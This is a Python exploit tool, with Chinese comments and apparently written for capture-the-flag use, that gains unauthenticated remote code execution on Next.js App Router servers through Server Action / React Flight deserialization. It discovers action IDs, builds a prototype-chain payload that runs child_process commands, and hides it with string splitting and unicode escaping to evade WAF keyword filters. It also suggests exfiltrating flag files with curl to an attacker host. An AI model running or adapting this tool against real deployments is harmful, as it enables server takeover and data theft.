#!/usr/bin/env python3
"""rsc.py —— Next.js Server Action / React Flight 反序列化 RCE 载荷器

【触发条件（只看观察到的形状）】
  · 目标是 Next.js App Router（页面 HTML 有 `_next/static`、`self.__next_f`）；
  · `POST /` 带 `Next-Action: <id>` 就会进入 Flight 反序列化（无需登录）；
  · 响应里出现 `resolved_model` / `$@` / `$B` / `thenable` 之类 Flight 关键字。

【核心判据】
  · Flight 的 `$` 引用语法能沿属性链取值：`$1:constructor:constructor` == `Function`；
    `_response._prefix` 会被当成**函数体**执行 → 等价于 `new Function(prefix)()`。
  · 要进异步分支必须先被识别为 thenable：`then` 指向 `$1:__proto__:then`，
    再配 `_chunks: "$Q2"` 与字段 2 的 `[]` 让 chunk 解析完成。
  · 命令回显靠 `throw new Error('PWN::'+out)`：框架把异常消息放进 500 响应。
    不回显时改外带（`curl`/写静态目录），别在这里硬猜。
  · Action ID 必须来自**目标自己的**构建产物（每个部署不同）；找不到时先跑 `discover`。

用法:
  rsc.py discover --url http://h:3000
  rsc.py payload --action <id> --cmd 'id;cat /flag*'
  rsc.py exec --url http://h:3000 --action <id> --cmd 'id' [--path /]
  rsc.py --selftest
退出码: 0 命令有回显（PWN::）/ 3 发送成功但无回显（给外带建议）/ 1 参数错误
"""
from __future__ import annotations

import argparse
import json
import re
import sys
import urllib.error
import urllib.request

CHAIN = {
    "then": "$1:__proto__:then",
    "status": "resolved_model",
    "reason": -1,
    "value": "{\"then\":\"$B1337\"}",
}


def js_prefix(cmd: str) -> str:
    """命令用字符串拼接拆开敏感标识符（绕简单关键字 WAF），输出嵌进异常回显。"""
    c = json.dumps(cmd)
    return ("var m=process;"
            "var cp=m['ma'+'inModule']['req'+'uire']('child'+'_process');"
            f"var o=cp['exe'+'cSync']({c}).toString();"
            "throw new Error('PWN::'+o);")


def esc_all(s: str) -> str:
    """把整段文本转成 JSON 的 \\uXXXX 序列（含外层引号）。

    为什么需要：某些服务端在 `decodeReply` **之前**对原始请求体做
    DENY 正则（`child_process`/`require`/`flag`/`token`… 一律拦）。
    但 `_prefix` 最终是 JSON 字符串，JSON 解析器会把 \\u0063 还原成 c ——
    所以把整段写成 \\uXXXX 后，原始字节里不含任何敏感子串，解码后仍是完整 JS。

    实测：同一目标下 `json.dumps` 的原始形态被
    `{"error":"request rejected"}` 拦掉，全转义后一次通过。
    """
    out = []
    for ch in s:
        o = ord(ch)
        if ch == '"':
            out.append('\\"')
        elif ch == "\\":
            out.append("\\\\")
        elif ch == "\n":
            out.append("\\n")
        elif ch == "\r":
            out.append("\\r")
        else:
            out.append("\\u%04x" % o)
    return '"' + "".join(out) + '"'


def build_fields(action: str, cmd: str, jspath: str = "",
                 unicode_escape: bool = False) -> dict[str, str]:
    prefix = js_prefix(cmd)
    field0 = {
        "then": "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value": "{\"then\":\"$B1337\"}",
        "_response": {
            "_prefix": prefix,
            "_chunks": "$Q2",
            "_formData": {"get": "$1:constructor:constructor"},
        },
    }
    if unicode_escape:
        # 只转义 _prefix（真正含敏感字面量的地方），其余字段保持普通 JSON，
        # 避免整体结构被改写而影响 Flight 解析。
        model = (
            '{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,'
            '"value":"{\\"then\\":\\"$B1337\\"}",'
            '"_response":{"_prefix":' + esc_all(prefix) +
            ',"_chunks":"$Q2","_formData":{"get":"$1:constructor:constructor"}}}'
        )
        return {"0": model, "1": '"$@0"', "2": "[]"}
    return {"0": json.dumps(field0, separators=(",", ":")),
            "1": '"$@0"',
            "2": "[]"}


def multipart(fields: dict[str, str], boundary: str = "----rscform7f3a") -> tuple[bytes, str]:
    parts = []
    for name, val in fields.items():
        parts.append(f"--{boundary}\r\n"
                     f'Content-Disposition: form-data; name="{name}"\r\n\r\n'
                     f"{val}\r\n")
    body = ("".join(parts) + f"--{boundary}--\r\n").encode()
    return body, f"multipart/form-data; boundary={boundary}"


def send(url: str, action: str, fields: dict[str, str], path: str = "/",
         timeout: int = 20) -> tuple[int, bytes]:
    body, ctype = multipart(fields)
    target = url.rstrip("/") + (path if path.startswith("/") else "/" + path)
    req = urllib.request.Request(target, data=body, method="POST")
    req.add_header("Content-Type", ctype)
    req.add_header("Next-Action", action)
    req.add_header("Accept", "text/x-component")
    req.add_header("User-Agent", "rsc/1")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read()
        except Exception:  # noqa: BLE001
            return e.code, b""
    except Exception as e:  # noqa: BLE001
        return 0, str(e).encode()


_PROTOCOL_ERRORS = (
    "unknown action", "request rejected", "not found", "invalid action",
    "method not allowed", "bad request", "unauthorized", "forbidden",
)


def _looks_like_protocol_error(text: str) -> bool:
    """区分「命令回显」与「协议层错误」。

    错 action / 被 WAF 拦时也会返回 error 字段，若把它当输出，
    就会把失败误报成成功。
    """
    t = (text or "").strip().lower()
    if not t:
        return True
    if len(t) > 64:
        return False       # 长文本基本是真实命令输出
    return any(p in t for p in _PROTOCOL_ERRORS)


def extract_output(body: bytes) -> str | None:
    """从响应里提取命令回显。

    按可靠性从高到低尝试多种形态（同一套 payload 在不同应用里
    的回显位置不同，只认 PWN:: 会把「其实成功了」误报成 no-echo）：

      1. PWN::<out>                          —— 本工具 _prefix 自带的标记
      2. {"ok":false,"error":"OUT:<out>"}    —— 常见 Node/Next 应用
      3. {"error":"...<out>"}                —— 通用 JSON 错误体
      4. Error: <out>                        —— 未包装的 node 异常
    """
    text = body.decode("utf-8", "replace")

    # 先走 JSON 解析：响应体里的换行是 \n 转义，
    # 用正则 `[^"\\\r\n]*` 会在第一个 \n 处截断 ——
    # 实测 `printf "line1\nline2\nline3"` 只回显 line1，直接丢数据。
    # JSON 解析能正确还原多行并剥掉 OUT:/PWN: 前缀。
    try:
        import json as _json
        doc = _json.loads(text)
        if isinstance(doc, dict):
            for key in ("error", "message", "detail", "stack"):
                val = doc.get(key)
                if isinstance(val, str) and val:
                    val = re.sub(r"^(OUT|PWN|RESULT):{1,2}\s?", "", val)
                    if val.strip():
                        return val.strip()
    except Exception:  # noqa: BLE001
        pass

    # 非 JSON 响应：允许转义序列，但不吃进后续 JSON 字段
    m = re.search(r'PWN::((?:[^"\\]|\\.)*)', text)
    if m:
        val = m.group(1)
        try:
            import json as _json
            val = _json.loads('"' + val + '"')
        except Exception:  # noqa: BLE001
            pass
        if val.strip():
            return val.strip()

    # 非 JSON：直接从文本里找 "error":"..." 或 Error: ...
    m = re.search(r'"error"\s*:\s*"((?:[^"\\]|\\.)*)"', text)
    if m:
        try:
            import json as _json
            val = _json.loads('"' + m.group(1) + '"')
        except Exception:  # noqa: BLE001
            val = m.group(1)
        val = re.sub(r"^(OUT|PWN|RESULT):{1,2}\s?", "", val).strip()
        if val:
            return val

    m = re.search(r"Error:\s*([^\r\n]+)", text)
    if m:
        return m.group(1).strip()
    return None


ACTION_PATTERNS = [
    re.compile(r"createServerReference\(\s*[\"']([0-9a-f]{16,64})[\"']"),
    re.compile(r"[\"']([0-9a-f]{40})[\"']"),
    re.compile(r"Next-Action[\"']?\s*[:=]\s*[\"']([^\"']{6,64})[\"']"),
    re.compile(r"\$ACTION_ID_([0-9a-zA-Z_\-]{6,64})"),
]

# 分层匹配：越靠前越可信，用于决定「先信谁」。
# 关键教训：ATLAS（900 分）把 action id 直接写在内联 <script> 里——
#   fetch('/', {headers:{'Next-Action':'a1b2c3d4'}})
# 而旧版 discover 只把 ACTION_PATTERNS[0]（createServerReference）用于 HTML，
# 其余模式只扫外链 JS chunk，于是内联 script 里的 id 永远看不到，
# 报「没找到 action id」，agent 只能去枚举 /_next/static/ 白费时间。
TIERED_PATTERNS = [
    # (名字, 正则, 是否适合扫整页 HTML)
    ("next-action-header", re.compile(
        r"Next-Action[\"']?\s*[:=]\s*[\"']([0-9a-zA-Z_.\-]{4,64})[\"']"), True),
    ("createServerReference", re.compile(
        r"createServerReference\(\s*[\"']([0-9a-f]{8,64})[\"']"), True),
    ("action-id-const", re.compile(
        r"\$ACTION_ID_([0-9a-zA-Z_\-]{6,64})"), True),
    # 40 位裸 hex 在整页里误报率高（构建 hash 也长这样），只在 JS chunk 里用
    ("bare-40hex", re.compile(r"[\"']([0-9a-f]{40})[\"']"), False),
]


def inline_scripts(html: str) -> list[tuple[int, str]]:
    """抽出内联 <script> 块的内容（跳过带 src 的外链标签）。

    返回 [(序号, 脚本正文)]。序号从 1 开始，用于在输出里指认来源。
    """
    out: list[tuple[int, str]] = []
    n = 0
    for m in re.finditer(r"<script\b([^>]*)>(.*?)</script\s*>", html,
                         re.S | re.I):
        attrs, body = m.group(1), m.group(2)
        if re.search(r"\bsrc\s*=", attrs, re.I):
            continue          # 外链脚本单独按 chunk 处理
        n += 1
        if body.strip():
            out.append((n, body))
    return out


def discover_ids(html: str) -> list[dict]:
    """从页面（含内联 script）挖 action id，带来源与置信度。

    纯函数，便于单测。返回 [{id, source, pattern}]，
    已按「先内联 script、后整页」排序并去重。
    """
    found: list[dict] = []
    seen: set[str] = set()

    def add(_id: str, source: str, pattern: str) -> None:
        if _id and _id not in seen:
            seen.add(_id)
            found.append({"id": _id, "source": source, "pattern": pattern})

    # 1) 内联 script 优先：那是最常见也最可靠的位置
    for idx, body in inline_scripts(html):
        for name, rx, _html_ok in TIERED_PATTERNS:
            for m in rx.finditer(body):
                add(m.group(1), f"inline-script#{idx}", name)

    # 2) 整页兜底（含 HTML 属性、注释、data-* 等）
    for name, rx, html_ok in TIERED_PATTERNS:
        if not html_ok:
            continue
        for m in rx.finditer(html):
            add(m.group(1), "page", name)
    return found


def cmd_discover(a) -> int:
    req = urllib.request.Request(a.url, headers={"User-Agent": "rsc/1"})
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            html = r.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001
        print(f"[miss] 取页面失败: {e}")
        return 3

    inline = inline_scripts(html)
    chunks = sorted(set(re.findall(r"/_next/static/[^\"'\s]+?\.js", html)))
    print(f"[page] {len(html)}B, inline-scripts={len(inline)}, chunks={len(chunks)}")

    hits = discover_ids(html)

    # 外链 chunk：40 位裸 hex 在这里误报率低，可以放心用
    for c in chunks[:20]:
        try:
            u = urllib.parse.urljoin(a.url, c)
            with urllib.request.urlopen(u, timeout=15) as r:
                js = r.read().decode("utf-8", "replace")
        except Exception:  # noqa: BLE001
            continue
        for name, rx, _ in TIERED_PATTERNS:
            for m in rx.finditer(js):
                if m.group(1) not in {h["id"] for h in hits}:
                    hits.append({"id": m.group(1), "source": c, "pattern": name})

    ver = re.search(r"next[\"'/@ ]{1,4}([0-9]+\.[0-9]+\.[0-9]+)",
                    html + "".join(b for _, b in inline))
    if ver:
        print(f"[version] next {ver.group(1)}")

    if hits:
        print(f"[ids] {len(hits)}:")
        for h in hits[:8]:
            print(f"  {h['id']:<44} <- {h['pattern']} @ {h['source']}")
        best = hits[0]
        print(f"\n[next] rsc.py exec --url {a.url} --action {best['id']} --cmd 'id'")
        if best["source"].startswith("inline-script"):
            print("[note] 该 id 写在页面内联 script 里 —— 常见于 fetch('/', "
                  "{headers:{'Next-Action':'<id>'}})，不在构建产物中。")
        return 0

    print("[miss] 没找到 action id。下一步：\n"
          "  · 看页面内联 <script> 里的 fetch() 调用（不只是外链 JS）；\n"
          "  · 抓浏览器 Network 里真实 Server Action 请求的 Next-Action 头；\n"
          "  · 或在 `_next/static/chunks/app/**` 里搜 40 位 hex / createServerReference。")
    return 3


def cmd_payload(a) -> int:
    fields = build_fields(a.action, a.cmd,
                          unicode_escape=bool(getattr(a, "unicode_escape", False)))
    print(f"[Next-Action] {a.action}")
    print(f"[boundary] ----rscform7f3a")
    for k, v in fields.items():
        print(f"  field {k}: {v[:400]}{'...' if len(v) > 400 else ''}")
    print("\n[curl]")
    print(f"""curl -s -X POST '{a.url.rstrip('/')}/' \\
  -H 'Next-Action: {a.action}' \\
  -F '0={fields["0"]}' \\
  -F '1={fields["1"]}' \\
  -F '2={fields["2"]}'""")
    print("\n[说明] 字段 0 的 `_prefix` 就是函数体；命令不回显时改成外带/写文件。")
    return 0


def cmd_exec(a) -> int:
    ue = bool(getattr(a, "unicode_escape", False))
    fields = build_fields(a.action, a.cmd, unicode_escape=ue)
    if ue:
        print("[mode] unicode-escape：_prefix 整段 \\uXXXX（绕原始字节黑名单）")
    st, body = send(a.url, a.action, fields, a.path)
    print(f"[http] {st}, {len(body)}B")
    txt = body.decode("utf-8", "replace")

    # 先判状态码：400/404/405 一定是「路径或 action 不对」，
    # 此时响应体里的 {"error":"unknown action"} 是协议错误，**不是命令回显**，
    # 不能当输出（否则错 action 会误报成功）。
    if st in (400, 404, 405):
        print(f"[miss] {st}：路径或 action id 不对。body={txt[:200]!r}")
        print("  下一步：`discover` 找真实 id；确认 POST 的是实际页面路径。")
        return 3

    out = extract_output(body)
    if out and not _looks_like_protocol_error(out):
        print(f"[HIT] 命令回显:\n{out}")
        return 0
    print(f"[no-echo] 请求被处理（{st}）但没有 PWN::。可能被 WAF 拦/异常被吞。")
    print(f"  body={txt[:300]!r}")
    print("  下一步：① 换 `_prefix` 的字符串拆分方式；② 改外带 "
          "`curl http://your-host/?x=$(cat /flag|base64 -w0)`；"
          "③ 写静态目录再 GET。")
    return 3


# ---------------------------------------------------------------- 自测
def selftest() -> int:
    import http.server
    import threading
    import urllib.parse

    fails = 0

    def chk(name, cond, extra=""):
        nonlocal fails
        print(f"[{'PASS' if cond else 'FAIL'}] {name}{(' ' + extra) if extra else ''}")
        if not cond:
            fails += 1

    captured = {}

    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            if self.path == "/":
                body = (b'<script src="/_next/static/chunks/main.js"></script>'
                        b'<script>self.__next_f=[]</script>')
                return self._send(200, body, "text/html")
            if self.path == "/inline":
                # ATLAS 形态：id 只写在内联 script 的 fetch 头里，
                # 没有外链 chunk、也不是 40 位 hex。
                body = (b'<!doctype html><html><body>'
                        b'<script>'
                        b"const r = await fetch('/', { method:'POST',\n"
                        b"  headers:{ 'Next-Action':'a1b2c3d4' } });"
                        b'</script></body></html>')
                return self._send(200, body, "text/html")
            if self.path.endswith(".js"):
                return self._send(
                    200, b'createServerReference("a1b2c3d4e5f60718")', "application/javascript")
            self._send(404, b"no")

        def do_POST(self):  # noqa: N802
            n = int(self.headers.get("Content-Length", 0))
            raw = self.rfile.read(n)
            ctype = self.headers.get("Content-Type", "")
            boundary = ctype.split("boundary=")[-1]
            parts = {}
            for chunk in raw.split(("--" + boundary).encode()):
                if b'name="' not in chunk:
                    continue
                name = chunk.split(b'name="')[1].split(b'"')[0].decode()
                val = chunk.split(b"\r\n\r\n", 1)[1].rsplit(b"\r\n", 1)[0].decode(
                    "utf-8", "replace")
                parts[name] = val
            captured["parts"] = parts
            captured["action"] = self.headers.get("Next-Action")
            if self.headers.get("Next-Action") != "a1b2c3d4e5f60718":
                return self._send(404, b'{"error":"unknown action"}', "application/json")
            ok = False
            try:
                f0 = json.loads(parts.get("0", "{}"))
                ok = (f0.get("then") == "$1:__proto__:then"
                      and f0["_response"]["_formData"]["get"] == "$1:constructor:constructor"
                      and "'exe'+'cSync'" in f0["_response"]["_prefix"]
                      and parts.get("1") == '"$@0"' and parts.get("2") == "[]")
            except Exception:  # noqa: BLE001
                ok = False
            if ok:
                self._send(500, b'{"ok":false,"error":"PWN::uid=0(root) flag=TEST{rsc_chain_ok}"}',
                           "application/json")
            else:
                self._send(400, b'{"error":"bad flight payload"}', "application/json")

        def _send(self, st, body, ctype):
            self.send_response(st)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):  # noqa: D401
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{srv.server_address[1]}"
    try:
        class D:
            url = base
        chk("discover 找到 action id", cmd_discover(D()) == 0)

        # --- 内联 script 形态（ATLAS 回归）---
        class DI:
            url = base + "/inline"

        print("[case] 内联 script 里的 Next-Action（无外链 chunk）")
        chk("discover 能从内联 script 挖到 id", cmd_discover(DI()) == 0)
        found = discover_ids(
            "<script>fetch('/',{headers:{'Next-Action':'a1b2c3d4'}})</script>")
        chk("内联 script 提取到 a1b2c3d4",
            any(f["id"] == "a1b2c3d4" for f in found),
            str([f["id"] for f in found]))
        chk("标注来源为内联 script",
            any(f["source"].startswith("inline-script") for f in found))
        # 不应把外链 script 当内联
        chk("外链 script 不计入内联",
            inline_scripts('<script src="/a.js"></script>'
                           '<script>var x=1</script>') == [(1, "var x=1")])

        class P:
            url = base
            action = "a1b2c3d4e5f60718"
            cmd = "id;cat /flag"
        chk("payload 结构可打印", cmd_payload(P()) == 0)

        class E:
            url = base
            action = "a1b2c3d4e5f60718"
            cmd = "id;cat /flag"
            path = "/"
        chk("exec 拿到命令回显", cmd_exec(E()) == 0)
        chk("字段结构被服务端接受",
            captured["parts"].get("1") == '"$@0"'
            and captured["parts"].get("2") == "[]"
            and "constructor:constructor" in captured["parts"].get("0", ""))
        chk("命令里含目标命令", "id;cat /flag" in captured["parts"].get("0", ""))
        chk("用字符串拼接规避关键字", "'child'+'_process'" in captured["parts"].get("0", ""))

        class E2(E):
            pass
        e2 = E2()
        e2.action = "deadbeef"
        chk("错误 action 不误报", cmd_exec(e2) == 3)
    finally:
        srv.shutdown()

    print(f"\n{'全部通过' if not fails else f'失败 {fails} 个'}")
    return 0 if not fails else 1


def _cli() -> int:
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="Next.js RSC / Server Action 反序列化 RCE")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("discover")
    p.add_argument("--url", required=True)
    p.set_defaults(fn=cmd_discover)
    p = sub.add_parser("payload")
    p.add_argument("--action", required=True)
    p.add_argument("--cmd", default="id")
    p.add_argument("--url", default="http://target/")
    p.add_argument("--unicode-escape", action="store_true")
    p.set_defaults(fn=cmd_payload)
    p = sub.add_parser("exec")
    p.add_argument("--url", required=True)
    p.add_argument("--action", required=True)
    p.add_argument("--cmd", required=True)
    p.add_argument("--path", default="/")
    p.add_argument("--unicode-escape", action="store_true",
                   help="把 _prefix 整段转成 \\uXXXX：绕「按原始字节做黑名单」的服务端")
    p.set_defaults(fn=cmd_exec)
    a = ap.parse_args()
    return a.fn(a)


if __name__ == "__main__":
    sys.exit(_cli())
